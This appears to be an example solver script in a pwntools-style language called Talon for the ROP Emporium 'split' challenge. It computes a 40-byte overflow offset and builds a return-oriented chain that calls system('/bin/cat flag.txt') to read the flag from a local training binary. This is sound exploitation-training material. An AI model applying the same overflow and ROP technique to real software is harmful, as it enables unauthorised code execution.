# split (ROP Emporium, x86-64) solved in Talon.
#
# The program reads 0x60 bytes into a 32-byte buffer, so 40 bytes reach the saved
# return address. It calls system("/bin/ls") in `usefulFunction`, and it holds a
# "/bin/cat flag.txt" string that nothing calls. The exploit is one call with one
# argument.
#
# `offset:` tells the solver how far the chain sits from the return address, so
# it pads the chain itself when the stack needs it. Without that, whether the
# call works depends on whether the chain happens to be two words or three.
#
# Run from the repository root on Linux:
#   talon run examples/ctf/split/solve.talon

let elf = Elf("./examples/ctf/split/split")
let rop = ROP("./examples/ctf/split/split")

let command = elf.search(b"/bin/cat flag.txt")[0]
let chain = rop.solve("call", target: elf.plt["system"], args: [command], offset: 40)

let payload = cyclic(40) + chain

let p = process("./split", cwd: "./examples/ctf/split")
recvuntil(p, b"> ")
sendline(p, payload)
print(str(recvuntil(p, b"}")))
